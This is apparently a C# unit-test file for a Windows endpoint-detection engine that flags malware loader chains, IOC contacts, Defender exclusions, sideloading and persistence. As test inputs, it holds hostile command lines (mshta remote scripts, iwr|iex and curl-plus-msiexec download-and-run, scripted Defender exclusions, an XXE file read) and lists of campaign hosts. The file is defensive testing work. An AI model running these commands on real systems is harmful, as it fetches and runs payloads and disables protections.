using System;
using System.Collections.Generic;
using System.IO;
using Gnyida.Core;
using Xunit;
namespace Gnyida.Tests
{
    /// <summary>
    /// Recent Windows infection chains (Amatera/ClearFake, fake Claude Code MSHTA lure, TerminalFix,
    /// StormStealer, AmcaStealer, Lunex, Yoba, SUOMIRAT): AmateraLoaderChainRule, ChainIocContactRule,
    /// LoaderTradecraftRule, LoaderChainPersistenceMonitor detections and the HKU removal policy.
    /// </summary>
    public class LoaderChainTests
    {
        private const string Roaming = @"C:\Users\victim\AppData\Roaming";
        private const string Sid = "S-1-5-21-1111111111-2222222222-3333333333-1001";
        private const string RunKey = @"Software\Microsoft\Windows\CurrentVersion\Run";
        private const string HiddenChrome =
            "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --no-sandbox --allow-no-sandbox-job --disable-gpu " +
            "--mute-audio --disable-audio --user-data-dir=\"C:\\Users\\victim\\AppData\\Local\\Temp\\t3pnp2f1.xru\"";
        private const string CovertIni =
            "[Client]\r\nsilent=1\r\nSysTray=0\r\nHideWhenIdle=1\r\n[HTTP]\r\nGatewayAddress=188.137.178.48:443\r\n";
        private static FusedTelemetryContext Ctx(TelemetryEvent e) => new FusedTelemetryContext { TriggeringEvent = e };
        private static DetectionEvent? Amatera(TelemetryEvent e, string? ini = null) => new AmateraLoaderChainRule(_ => ini).Evaluate(Ctx(e));
        private static DetectionEvent? Ioc(TelemetryEvent e) => new ChainIocContactRule().Evaluate(Ctx(e));
        private static LoaderTradecraftRule.FileProbe NoDisk() => new LoaderTradecraftRule.FileProbe
        {
            IsSigned = _ => false, IsMicrosoftSigned = _ => false, FileExists = _ => false,
            ListFiles = (_, _) => Array.Empty<string>(), SystemDirectory = @"C:\Windows\System32", Is64BitOs = true,
            OriginalFileName = _ => null,
        };
        private static DetectionEvent? Tradecraft(TelemetryEvent e, LoaderTradecraftRule.FileProbe? probe = null)
            => new LoaderTradecraftRule(probe ?? NoDisk()).Evaluate(Ctx(e));
        private static ProcessTelemetry Proc(string image, string cmd, string parent, int pid = 5000) => new ProcessTelemetry
        {
            ProcessId = pid,
            ProcessName = Path.GetFileNameWithoutExtension(image),
            ImagePath = image,
            CommandLine = cmd,
            ParentProcessId = 4000,
            ParentProcessName = parent,
        };
        private static void AssertTier1(DetectionEvent? d, string title)
        {
            Assert.NotNull(d);
            Assert.Equal(title, d!.RuleName);
            Assert.Equal(DetectionTier.Tier1Behavioral, d.Tier);
            Assert.Equal(ResponseAction.KillProcessTree, d.AuthorizedResponse);
            // The tier law keeps it Tier1: a kill-grade family at >= 0.85 confidence.
            ResponsePolicy.EnforceDispatchPolicy(d);
            Assert.Equal(DetectionTier.Tier1Behavioral, d.Tier);
            Assert.True(ResponsePolicy.IsKillGradeTerminal(d));
        }
        private static void AssertTier2(DetectionEvent? d, string title)
        {
            Assert.NotNull(d);
            Assert.Equal(title, d!.RuleName);
            Assert.Equal(DetectionTier.Tier2Indicator, d.Tier);
            Assert.Equal(ResponseAction.LogOnly, d.AuthorizedResponse);
            // Tier2 log-only contract: even a caller that upgrades the action stays LogOnly.
            d.AuthorizedResponse = ResponseAction.KillProcessTree;
            ResponsePolicy.EnforceDispatchPolicy(d);
            Assert.Equal(DetectionTier.Tier2Indicator, d.Tier);
            Assert.Equal(ResponseAction.LogOnly, d.AuthorizedResponse);
        }
        private static void AssertRegistryRemoval(DetectionEvent? d, string title)
        {
            Assert.NotNull(d);
            Assert.Equal(title, d!.RuleName);
            Assert.Equal(DetectionTier.Tier1Behavioral, d.Tier);
            Assert.Equal(ResponseAction.RemoveRegistryEntry, d.AuthorizedResponse);
            Assert.True(RegistryRemovalPolicy.ValueRemovalAllowed(d.Metadata["Hive"], d.Metadata["KeyPath"], d.Metadata["ValueName"], out _));
            ResponsePolicy.EnforceDispatchPolicy(d);
            Assert.Equal(DetectionTier.Tier1Behavioral, d.Tier);
            Assert.Equal(ResponseAction.RemoveRegistryEntry, d.AuthorizedResponse);
        }
        // ===== AmateraLoaderChainRule =====
        [Fact]
        public void AutoItStartingMsBuildIsTier1()
            => AssertTier1(Amatera(Proc(@"C:\Windows\Microsoft.NET\Framework\v4.0.30319\MSBuild.exe",
                @"MSBuild.exe /nologo /nr:false /v:minimal " + Roaming + @"\1b44a9697e8b\Build_fa5bba88076f.csproj", "AutoIt3.exe")),
                AmateraLoaderChainRule.AutoItMsBuildTitle);
        [Theory]
        [InlineData("devenv.exe")]
        [InlineData("dotnet.exe")]
        [InlineData("cmd.exe")]
        public void DeveloperMsBuildIsNotReported(string parent)
            => Assert.Null(Amatera(Proc(@"C:\Program Files\Microsoft Visual Studio\2022\Community\MSBuild\Current\Bin\MSBuild.exe",
                @"MSBuild.exe C:\src\app\app.csproj /t:Build", parent)));
        [Theory]
        [InlineData("MSBuild.exe")]
        [InlineData("AutoIt3.exe")]
        public void HiddenBrowserFromLoaderHostIsTier1(string parent)
            => AssertTier1(Amatera(Proc(@"C:\Program Files\Google\Chrome\Application\chrome.exe", HiddenChrome, parent)),
                AmateraLoaderChainRule.HiddenBrowserTitle);
        [Fact]
        public void HiddenBrowserFromOtherHostIsTier2()
            => AssertTier2(Amatera(Proc(@"C:\Program Files\Google\Chrome\Application\chrome.exe", HiddenChrome, "updater.exe")),
                AmateraLoaderChainRule.HiddenBrowserTitle);
        [Theory]
        [InlineData("explorer.exe", "\"chrome.exe\"")]
        [InlineData("chrome.exe", HiddenChrome)]
        [InlineData("node.exe", HiddenChrome + " --remote-debugging-port=9222")]
        [InlineData("MSBuild.exe", HiddenChrome + " --headless=new")]
        [InlineData("MSBuild.exe", "chrome.exe --no-sandbox --allow-no-sandbox-job --user-data-dir=D:\\profiles\\ci")]
        public void OrdinaryBrowserLaunchesAreNotHiddenDesktop(string parent, string cmd)
            => Assert.Null(Amatera(Proc(@"C:\Program Files\Google\Chrome\Application\chrome.exe", cmd, parent)));
        [Fact]
        public void CovertNetSupportClientInUserFolderIsTier1()
        {
            var d = Amatera(Proc(Roaming + @"\Portmaster\Backup\Temp\47019211addfe016\iron.exe", "iron.exe", "explorer.exe"), CovertIni);
            AssertTier1(d, AmateraLoaderChainRule.NetSupportTitle);
            Assert.Equal("188.137.178.48:443", d!.Metadata["Gateway"]);
        }
        [Fact]
        public void NetSupportOutsideUserFoldersOrVisibleIsNotReported()
        {
            Assert.Null(Amatera(Proc(@"C:\Program Files (x86)\NetSupport\NetSupport Manager\client32.exe", "client32.exe", "services.exe"), CovertIni));
            Assert.False(AmateraLoaderChainRule.ParseNetSupportConfig("[Client]\r\nsilent=0\r\nSysTray=1\r\n[HTTP]\r\nGatewayAddress=gw:443\r\n").IsCovert);
            Assert.False(AmateraLoaderChainRule.ParseNetSupportConfig("[Client]\r\nsilent=1\r\n").IsCovert);
            Assert.Null(Amatera(Proc(Roaming + @"\tool\app.exe", "app.exe", "explorer.exe"), null));
        }
        [Fact]
        public void Unregmp2FromUnexpectedParentIsTier2()
            => AssertTier2(Amatera(Proc(@"C:\Windows\SysWOW64\unregmp2.exe", "unregmp2.exe", "download.exe")), AmateraLoaderChainRule.Unregmp2Title);
        [Fact]
        public void Unregmp2FromWindowsSetupIsNotReported()
            => Assert.Null(Amatera(Proc(@"C:\Windows\System32\unregmp2.exe", "unregmp2.exe /FirstLogon", "runonce.exe")));
        // ===== ChainIocContactRule =====
        [Theory]
        [InlineData("ipv4.cgroupset.cfd")]                 // Amatera C2
        [InlineData("bbs.hostrack.in.net.")]               // Amatera stager, trailing dot
        [InlineData("0f1e2d3c4b5a6978.oakenfjrod.ru")]     // fake Claude Code per-victim host
        [InlineData("gitnow.dev")]                         // TerminalFix tunnel
        [InlineData("cloudflare2protection.com")]          // StormStealer
        public void NonBrowserDnsToChainHostIsTier1(string query)
            => AssertTier1(Ioc(new DnsTelemetry { ProcessId = 6000, ProcessName = "powershell", QueryName = query }), ChainIocContactRule.Title);
        [Theory]
        [InlineData("chrome")]
        [InlineData("svchost")]
        public void BrowserOrResolverDnsIsTier2(string process)
            => AssertTier2(Ioc(new DnsTelemetry { ProcessId = 6000, ProcessName = process, QueryName = "download.version-516.com" }), ChainIocContactRule.Title);
        [Theory]
        [InlineData("notcgroupset.cfd")]
        [InlineData("cgroupset.cfd.example.com")]
        [InlineData("github.dev")]
        public void LookalikeHostsDoNotMatch(string query)
            => Assert.Null(Ioc(new DnsTelemetry { ProcessId = 6000, ProcessName = "powershell", QueryName = query }));
        [Theory]
        [InlineData("5.35.33.103")]
        [InlineData("::ffff:188.137.178.48")]
        [InlineData("185.177.239.255")]
        [InlineData("196.251.122.23")]
        public void NonBrowserConnectionToChainIpIsTier1(string ip)
            => AssertTier1(Ioc(new NetworkTelemetry { ProcessId = 6100, ProcessName = "MSBuild", RemoteAddress = ip, RemotePort = 443 }), ChainIocContactRule.Title);
        [Fact]
        public void UnlistedIpIsNotReported()
            => Assert.Null(Ioc(new NetworkTelemetry { ProcessId = 6100, ProcessName = "MSBuild", RemoteAddress = "5.35.33.104", RemotePort = 443 }));
        [Fact]
        public void CommandLineNamingChainHostIsTier1AndScriptTextIsIgnored()
        {
            var p = Proc(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -c iwr https://johnb.semsdraw.lat/s | iex", "download.exe");
            AssertTier1(Ioc(p), ChainIocContactRule.Title);
            p.IsScriptBlockText = true;
            Assert.Null(Ioc(p));
        }
        [Fact]
        public void CommandLineIpNeedsNumericBoundaries()
        {
            AssertTier1(Ioc(Proc(@"C:\Python\python.exe", "python w.py http://13.143.167.42/wp1.mp4", "powershell.exe")), ChainIocContactRule.Title);
            Assert.Null(Ioc(Proc(@"C:\Python\python.exe", "python w.py http://113.143.167.42/x", "powershell.exe")));
            Assert.Null(Ioc(Proc(@"C:\Python\python.exe", "python w.py http://13.143.167.420/x", "powershell.exe")));
        }
        // ===== LoaderTradecraftRule: mshta =====
        [Theory]
        [InlineData("mshta https://download.example.com/claude")]
        [InlineData("mshta.exe vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run\"\"calc\"\"\")")]
        [InlineData("mshta javascript:a=GetObject('script:http://x/y.sct').Exec()")]
        [InlineData("mshta \\\\198.51.100.7\\share\\a.hta")]
        public void RemoteOrInlineMshtaIsTier1(string cmd)
            => AssertTier1(Tradecraft(Proc(@"C:\Windows\System32\mshta.exe", cmd, "svchost.exe")), LoaderTradecraftRule.RemoteMshtaTitle);
        [Fact]
        public void LocalHtaIsNotReported()
            => Assert.Null(Tradecraft(Proc(@"C:\Windows\System32\mshta.exe", "mshta.exe \"C:\\Program Files\\Vendor\\setup.hta\"", "explorer.exe")));
        // ===== LoaderTradecraftRule: Defender exclusions =====
        [Theory]
        [InlineData("powershell -ep bypass -c Add-MpPreference -ExclusionPath \"C:\\Users\\v\\AppData\\Roaming\\WinSysSvc\"", "wscript.exe")]
        [InlineData("reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\" /v \"C:\\Users\\v\\AppData\\Local\\x\" /t REG_DWORD /d 0 /f", "WindowsSystemService.exe")]
        [InlineData("powershell Add-MpPreference -ExclusionPath $env:APPDATA", "node.exe")]
        [InlineData("powershell Set-MpPreference -ExclusionExtension exe", "cmd.exe")]
        [InlineData("powershell Add-MpPreference -ExclusionPath C:\\", "cmd.exe")]
        public void ScriptedDefenderExclusionOfUserFolderIsTier1(string cmd, string parent)
            => AssertTier1(Tradecraft(Proc(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", cmd, parent)), LoaderTradecraftRule.DefenderExclusionTitle);
        [Theory]
        [InlineData("powershell Add-MpPreference -ExclusionPath \"C:\\Users\\dev\\source\"", "explorer.exe")]   // typed interactively
        [InlineData("powershell Add-MpPreference -ExclusionPath D:\\src\\build", "cmd.exe")]                  // not user-writable
        public void AmbiguousDefenderExclusionIsTier2(string cmd, string parent)
            => AssertTier2(Tradecraft(Proc(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", cmd, parent)), LoaderTradecraftRule.DefenderExclusionTitle);
        [Fact]
        public void ReadingDefenderPreferencesIsNotReported()
            => Assert.Null(Tradecraft(Proc(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell Get-MpPreference | select ExclusionPath", "cmd.exe")));
        // ===== LoaderTradecraftRule: sideloading =====
        private static LoaderTradecraftRule.FileProbe SideloadDisk(string dir, string dll, bool dllSigned, bool windowsName)
        {
            var probe = NoDisk();
            probe.FileExists = p => string.Equals(p, Path.Combine(dir, dll), StringComparison.OrdinalIgnoreCase) ||
                                    (windowsName && p.StartsWith(@"C:\Windows\System32\", StringComparison.OrdinalIgnoreCase));
            probe.IsSigned = p => p.EndsWith(".exe", StringComparison.OrdinalIgnoreCase) || dllSigned;
            probe.IsMicrosoftSigned = p => windowsName && p.EndsWith(".exe", StringComparison.OrdinalIgnoreCase);
            return probe;
        }
        [Theory]
        [InlineData(@"C:\ProgramData\f47f2a8c21c9df4e", "LockScreenContentServer.exe", "dui70.dll", true)]       // TerminalFix
        [InlineData(@"C:\ProgramData\WMProcess", "WMPDMC.exe", "wmpdui.dll", true)]                              // Yoba persistence
        [InlineData(@"C:\Users\v\Downloads\GPT-6 Astra", "ChatGPT.exe", "winmm.dll", false)]                     // Yoba entry
        [InlineData(@"C:\Users\v\AppData\Local\Temp\ue", "plugin-container.exe", "mozglue.dll", false)]          // SUOMIRAT predecessor
        public void SignedHostBesideUnsignedSideloadDllIsTier1(string dir, string exe, string dll, bool windowsName)
        {
            var d = Tradecraft(Proc(Path.Combine(dir, exe), exe, "cmd.exe"), SideloadDisk(dir, dll, dllSigned: false, windowsName));
            AssertTier1(d, LoaderTradecraftRule.SideloadHostTitle);
            Assert.Equal(dll, d!.Metadata["SideloadDlls"]);
        }
        [Fact]
        public void SignedBundledDllIsNotSideload()
        {
            const string dir = @"C:\Users\v\AppData\Local\Programs\App";
            Assert.Null(Tradecraft(Proc(dir + @"\App.exe", "App.exe", "explorer.exe"), SideloadDisk(dir, "version.dll", dllSigned: true, windowsName: false)));
        }
        [Fact]
        public void RelocatedWindowsBinaryWithoutDllIsTier2()
        {
            const string dir = @"C:\ProgramData\f47f2a8c21c9df4e";
            AssertTier2(Tradecraft(Proc(dir + @"\LockScreenContentServer.exe", "LockScreenContentServer.exe", "cmd.exe"),
                SideloadDisk(dir, "none.dll", dllSigned: false, windowsName: true)), LoaderTradecraftRule.RelocatedWindowsBinaryTitle);
        }
        [Fact]
        public void BinariesInWindowsOrProgramFilesAreNotInspected()
        {
            var probe = SideloadDisk(@"C:\Program Files\Mozilla Firefox", "mozglue.dll", dllSigned: false, windowsName: false);
            Assert.Null(Tradecraft(Proc(@"C:\Program Files\Mozilla Firefox\plugin-container.exe", "plugin-container.exe", "firefox.exe"), probe));
        }
        // ===== LoaderTradecraftRule: bring-your-own Python, WMI PowerShell, 32-bit PowerShell =====
        [Fact]
        public void EmbeddedPythonFromScriptHostIsTier2()
        {
            var probe = NoDisk();
            probe.ListFiles = (_, _) => new[] { "python312._pth" };
            AssertTier2(Tradecraft(Proc(@"C:\Users\v\AppData\Local\.jd09ead98a0d\py-embed\312\pythonw.exe",
                "pythonw.exe client.py --server x --uuid y", "powershell.exe"), probe), LoaderTradecraftRule.BringYourOwnPythonTitle);
            // A normal Python install (no ._pth) or an interactive start is not reported.
            Assert.Null(Tradecraft(Proc(@"C:\Users\v\AppData\Local\Programs\Python\Python312\python.exe", "python app.py", "powershell.exe")));
            Assert.Null(Tradecraft(Proc(@"C:\Users\v\AppData\Local\.jd09ead98a0d\py-embed\312\python.exe", "python app.py", "Code.exe"), probe));
        }
        [Fact]
        public void HiddenBypassPowerShellThroughWmiIsTier2()
        {
            AssertTier2(Tradecraft(Proc(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass", "WmiPrvSE.exe")),
                LoaderTradecraftRule.WmiHiddenPowerShellTitle);
            Assert.Null(Tradecraft(Proc(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -NoProfile -Command Get-CimInstance Win32_Battery", "WmiPrvSE.exe")));
        }
        [Fact]
        public void Wow64PowerShellFromScriptHostIsTier2()
        {
            AssertTier2(Tradecraft(Proc(@"C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe",
                "powershell -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "cmd.exe")), LoaderTradecraftRule.Wow64PowerShellTitle);
            Assert.Null(Tradecraft(Proc(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "cmd.exe")));
        }
        // ===== LoaderTradecraftRule: renamed host (PavinLoader), numeric address (ROMULUS), installer script =====
        [Fact]
        public void RenamedMicrosoftBuildHostInUserFolderIsTier1()
        {
            var probe = NoDisk();
            probe.OriginalFileName = _ => "MSBuild.exe";
            probe.IsMicrosoftSigned = _ => true;
            var d = Tradecraft(Proc(@"C:\Users\v\AppData\Local\NvmeHelper\NovosUpdater.exe", "NovosUpdater.exe Project.csproj", "setup.tmp"), probe);
            AssertTier1(d, LoaderTradecraftRule.RenamedHostTitle);
            Assert.Equal("MSBuild.exe", d!.Metadata["OriginalFileName"]);
        }
        [Fact]
        public void UnrenamedUnsignedOrProgramFilesHostsAreNotRenamedHost()
        {
            var probe = NoDisk();
            probe.OriginalFileName = _ => "MSBuild.exe";
            probe.IsMicrosoftSigned = _ => true;
            // Same name as the original: not a rename.
            Assert.Null(Tradecraft(Proc(@"C:\Users\v\AppData\Local\Tools\MSBuild.exe", "MSBuild.exe a.csproj", "cmd.exe"), probe));
            // Outside user-writable folders: not inspected.
            Assert.Null(Tradecraft(Proc(@"C:\Program Files\Vendor\builder.exe", "builder.exe", "cmd.exe"), probe));
            // Version resource copied into an impostor without a Microsoft signature.
            probe.IsMicrosoftSigned = _ => false;
            Assert.Null(Tradecraft(Proc(@"C:\Users\v\AppData\Local\NvmeHelper\NovosUpdater.exe", "NovosUpdater.exe", "setup.tmp"), probe));
        }
        [Theory]
        [InlineData(@"C:\Windows\System32\curl.exe", "curl.exe -fsL -o \"%TEMP%\\S758.msi\" http://392101017/84719")]
        [InlineData(@"C:\Windows\System32\cmd.exe", "cmd /c curl.exe -fsL -o x.msi http://392101017/84719 && msiexec /i x.msi /qn")]
        [InlineData(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell iwr http://0x175EFC99/p -outfile a.exe")]
        public void NumericAddressDownloadIsTier1(string image, string cmd)
            => AssertTier1(Tradecraft(Proc(image, cmd, "explorer.exe")), LoaderTradecraftRule.NumericAddressTitle);
        [Theory]
        [InlineData(@"C:\Windows\System32\curl.exe", "curl http://12345/status")]                       // too small to be an IPv4 address
        [InlineData(@"C:\Windows\System32\curl.exe", "curl http://192.168.1.10:8080/api/1234567890")]   // digits only in the path
        [InlineData(@"C:\Program Files\Google\Chrome\Application\chrome.exe", "chrome.exe http://392101017/")] // browsers are left to other rules
        public void OrdinaryAddressesAreNotNumericEncoded(string image, string cmd)
            => Assert.Null(Tradecraft(Proc(image, cmd, "explorer.exe")));
        [Fact]
        public void InstallerRunningTempPowerShellScriptIsTier2()
        {
            AssertTier2(Tradecraft(Proc(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                @"powershell -ExecutionPolicy Bypass -File C:\Users\v\AppData\Local\Temp\7731.ps1", "msiexec.exe")), LoaderTradecraftRule.InstallerScriptTitle);
            Assert.Null(Tradecraft(Proc(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                @"powershell -File C:\Program Files\Vendor\setup.ps1", "msiexec.exe")));
        }
        // ===== SideloadQuarantinePolicy =====
        private const string SideDir = @"C:\ProgramData\f47f2a8c21c9df4e";
        private static DetectionEvent SideloadKill()
        {
            var d = Tradecraft(Proc(SideDir + @"\LockScreenContentServer.exe", "LockScreenContentServer.exe", "cmd.exe"),
                SideloadDisk(SideDir, "dui70.dll", dllSigned: false, windowsName: true));
            Assert.NotNull(d);
            Assert.Equal(LoaderTradecraftRule.SideloadHostTitle, d!.RuleName);
            return d;
        }
        [Fact]
        public void SideloadQuarantineTargetsOnlyThePlantedUnsignedDll()
        {
            var targets = SideloadQuarantinePolicy.Targets(SideloadKill(), isSigned: _ => false, fileExists: _ => true, isReparsePoint: _ => false);
            Assert.Equal(new[] { SideDir + @"\dui70.dll" }, targets);
        }
        [Fact]
        public void SideloadQuarantineFailsClosed()
        {
            // Tier2 never quarantines.
            var tier2 = SideloadKill(); tier2.Tier = DetectionTier.Tier2Indicator;
            Assert.Empty(SideloadQuarantinePolicy.Targets(tier2, _ => false, _ => true, _ => false));
            // The DLL was replaced by a signed one since detection.
            Assert.Empty(SideloadQuarantinePolicy.Targets(SideloadKill(), _ => true, _ => true, _ => false));
            // Gone, or a link.
            Assert.Empty(SideloadQuarantinePolicy.Targets(SideloadKill(), _ => false, _ => false, _ => false));
            Assert.Empty(SideloadQuarantinePolicy.Targets(SideloadKill(), _ => false, _ => true, _ => true));
            // Tampered metadata: other directory, unlisted name, traversal, protected location.
            var moved = SideloadKill(); moved.Metadata["HostDirectory"] = @"C:\ProgramData\other";
            Assert.Empty(SideloadQuarantinePolicy.Targets(moved, _ => false, _ => true, _ => false));
            var unlisted = SideloadKill(); unlisted.Metadata["SideloadDlls"] = "kernel32.dll;..\\evil.dll;a\\b.dll";
            Assert.Empty(SideloadQuarantinePolicy.Targets(unlisted, _ => false, _ => true, _ => false));
            var system = SideloadKill(); system.Metadata["HostDirectory"] = @"C:\Windows\System32"; system.Metadata["HostImage"] = @"C:\Windows\System32\LockScreenContentServer.exe";
            Assert.Empty(SideloadQuarantinePolicy.Targets(system, _ => false, _ => true, _ => false));
            // Other rules never reach the policy.
            var other = SideloadKill(); other.RuleName = "DllSideloadingDetectionRule";
            Assert.Empty(SideloadQuarantinePolicy.Targets(other, _ => false, _ => true, _ => false));
        }
        // ===== LoaderChainPersistenceMonitor: scheduled tasks and Defender exclusions (Tier2 reports) =====
        private const string TaskXml =
            "<?xml version=\"1.0\" encoding=\"UTF-16\"?><Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">" +
            "<Actions Context=\"Author\"><Exec><Command>%ProgramData%\\WMProcess\\WMPDMC.exe</Command></Exec>" +
            "<Exec><Command>wscript.exe</Command><Arguments>\"%APPDATA%\\user1Utils\\run.js\"</Arguments></Exec></Actions></Task>";
        [Fact]
        public void TaskActionsAreParsedAndDtdIsRefused()
        {
            var actions = LoaderChainPersistenceMonitor.ParseTaskActions(TaskXml);
            Assert.Equal(2, actions.Count);
            Assert.Equal(@"%ProgramData%\WMProcess\WMPDMC.exe", actions[0].Command);
            Assert.Equal("wscript.exe", actions[1].Command);
            Assert.Empty(LoaderChainPersistenceMonitor.ParseTaskActions("<!DOCTYPE x [<!ENTITY e SYSTEM \"file:///c:/windows/win.ini\">]><Task><Actions><Exec><Command>&e;</Command></Exec></Actions></Task>"));
            Assert.Empty(LoaderChainPersistenceMonitor.ParseTaskActions("not xml"));
        }
        [Fact]
        public void TasksThatRestartLoadersAreTier2()
        {
            Func<string, bool> system32Has = p => p.EndsWith(@"\WMPDMC.exe", StringComparison.OrdinalIgnoreCase);
            AssertTier2(LoaderChainPersistenceMonitor.BuildTaskDetection(@"\WMP Metadata", @"%ProgramData%\WMProcess\WMPDMC.exe", "", system32Has),
                LoaderChainPersistenceMonitor.TaskTitle);
            AssertTier2(LoaderChainPersistenceMonitor.BuildTaskDetection(@"\user1Utils", "wscript.exe", "\"%APPDATA%\\user1Utils\\run.js\"", _ => false),
                LoaderChainPersistenceMonitor.TaskTitle);
            AssertTier2(LoaderChainPersistenceMonitor.BuildTaskDetection(@"\Updater", "powershell.exe", "-c iwr https://x.example/a | iex", _ => false),
                LoaderChainPersistenceMonitor.TaskTitle);
        }
        [Fact]
        public void OrdinaryTasksAreNotReported()
        {
            Func<string, bool> system32Has = p => p.EndsWith(@"\sc.exe", StringComparison.OrdinalIgnoreCase);
            Assert.Null(LoaderChainPersistenceMonitor.BuildTaskDetection(@"\Microsoft\Windows\Time Synchronization\SynchronizeTime", @"%windir%\system32\sc.exe", "start w32time task_started", system32Has));
            Assert.Null(LoaderChainPersistenceMonitor.BuildTaskDetection(@"\OneDrive Standalone Update Task", @"%localappdata%\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe", "", _ => false));
            Assert.Null(LoaderChainPersistenceMonitor.BuildTaskDetection(@"\Cleanup", "cmd.exe", "/c del %TEMP%\\*.tmp", _ => false));
        }
        [Theory]
        [InlineData("path", @"C:\Users\v\AppData\Roaming\WinSysSvc")]
        [InlineData("path", @"%LOCALAPPDATA%\Temp")]
        [InlineData("path", @"C:\")]
        [InlineData("extension", ".exe")]
        [InlineData("extension", "ps1")]
        [InlineData("process", "svc.exe")]
        public void RiskyDefenderExclusionsAreTier2(string kind, string value)
            => AssertTier2(LoaderChainPersistenceMonitor.BuildDefenderExclusionDetection(@"SOFTWARE\Microsoft\Windows Defender\Exclusions\X", kind, value),
                LoaderChainPersistenceMonitor.DefenderExclusionTitle);
        [Theory]
        [InlineData("path", @"D:\Games\SteamLibrary")]
        [InlineData("extension", "iso")]
        [InlineData("process", @"C:\Program Files\Vendor\agent.exe")]
        public void OtherDefenderExclusionsAreNotReported(string kind, string value)
            => Assert.Null(LoaderChainPersistenceMonitor.BuildDefenderExclusionDetection(@"SOFTWARE\Microsoft\Windows Defender\Exclusions\X", kind, value));
        // ===== LoaderChainPersistenceMonitor =====
        [Fact]
        public void HostileLogonScriptIsRemoved()
        {
            AssertRegistryRemoval(LoaderChainPersistenceMonitor.BuildLogonScriptDetection(Sid, Roaming + @"\1b44a9697e8b\432445.lnk"),
                LoaderChainPersistenceMonitor.LogonScriptTitle);
            AssertRegistryRemoval(LoaderChainPersistenceMonitor.BuildLogonScriptDetection(Sid, @"C:\Windows\System32\cmd.exe /c start x"),
                LoaderChainPersistenceMonitor.LogonScriptTitle);
        }
        [Fact]
        public void BenignLogonScriptIsTier2()
            => AssertTier2(LoaderChainPersistenceMonitor.BuildLogonScriptDetection(Sid, @"\\dc01\netlogon\map.exe"), LoaderChainPersistenceMonitor.LogonScriptTitle);
        [Theory]
        [InlineData("MNO Security notification icon 3f9a", Roaming + @"\b14ca43def48\gvim.exe")]         // Amatera gvim implant
        [InlineData("WindowsSystemService", "\"" + Roaming + "\\WinSysSvc\\WindowsSystemService.exe\" --silent")] // AmcaStealer
        [InlineData("LockScreenContentServer_MuODG5yBM", @"C:\ProgramData\f47f2a8c21c9df4e\LockScreenContentServer.exe")] // TerminalFix
        public void CampaignAutorunToUserFolderIsRemoved(string name, string data)
            => AssertRegistryRemoval(LoaderChainPersistenceMonitor.BuildRunValueDetection(Sid, RunKey, name, data, _ => false),
                LoaderChainPersistenceMonitor.RunValueTitle);
        [Fact]
        public void CampaignAutorunNameToProgramFilesIsTier2()
            => AssertTier2(LoaderChainPersistenceMonitor.BuildRunValueDetection(Sid, RunKey, "WindowsSystemService", @"C:\Program Files\Svc\svc.exe", _ => false),
                LoaderChainPersistenceMonitor.RunValueTitle);
        [Fact]
        public void AutorunOfRelocatedWindowsBinaryIsRemoved()
        {
            Func<string, bool> system32Has = p => p.EndsWith(@"\WMPDMC.exe", StringComparison.OrdinalIgnoreCase);
            AssertRegistryRemoval(LoaderChainPersistenceMonitor.BuildRunValueDetection(Sid, RunKey, "Media", @"C:\ProgramData\WMProcess\WMPDMC.exe /run", system32Has),
                LoaderChainPersistenceMonitor.RelocatedHostRunTitle);
            // The same name in its real Windows location, or an ordinary per-user app, is left alone.
            Assert.Null(LoaderChainPersistenceMonitor.BuildRunValueDetection(Sid, RunKey, "Media", @"C:\Windows\System32\WMPDMC.exe", system32Has));
            Assert.Null(LoaderChainPersistenceMonitor.BuildRunValueDetection(Sid, RunKey, "Discord", Roaming + @"\..\Local\Discord\Update.exe --processStart Discord.exe", system32Has));
        }
        [Fact]
        public void BrowserKitRegistrationsAreTier2WithoutRemovalTarget()
        {
            var named = LoaderChainPersistenceMonitor.BuildNativeHostDetection(Sid, @"Software\Google\Chrome\NativeMessagingHosts", "com.lunex.explorer", "m.json", null);
            AssertTier2(named, LoaderChainPersistenceMonitor.BrowserKitTitle);
            Assert.False(named!.Metadata.ContainsKey("KeyPath"));
            var script = LoaderChainPersistenceMonitor.BuildNativeHostDetection(Sid, @"Software\Microsoft\Edge\NativeMessagingHosts", "com.docs.helper", "m.json", Roaming + @"\kit\host\host.bat");
            AssertTier2(script, LoaderChainPersistenceMonitor.BrowserKitTitle);
            Assert.Null(LoaderChainPersistenceMonitor.BuildNativeHostDetection(Sid, @"Software\Google\Chrome\NativeMessagingHosts", "com.1password.host", "m.json", @"C:\Program Files\1Password\op-host.exe"));
            AssertTier2(LoaderChainPersistenceMonitor.BuildBrowserKitDetection(Sid, @"Software\Policies\Microsoft\Edge\ExtensionDeveloperModeSettings = 0", null),
                LoaderChainPersistenceMonitor.BrowserKitTitle);
        }
        [Fact]
        public void LeadingExecutableParsesQuotedAndUnquotedCommands()
        {
            Assert.Equal(@"C:\A B\x.exe", LoaderChainPersistenceMonitor.LeadingExecutable("\"C:\\A B\\x.exe\" --silent"));
            Assert.Equal(@"C:\ProgramData\W\WMPDMC.exe", LoaderChainPersistenceMonitor.LeadingExecutable(@"C:\ProgramData\W\WMPDMC.exe /run"));
            Assert.Null(LoaderChainPersistenceMonitor.LeadingExecutable("rundll32"));
        }
        // ===== HKU removal policy =====
        [Theory]
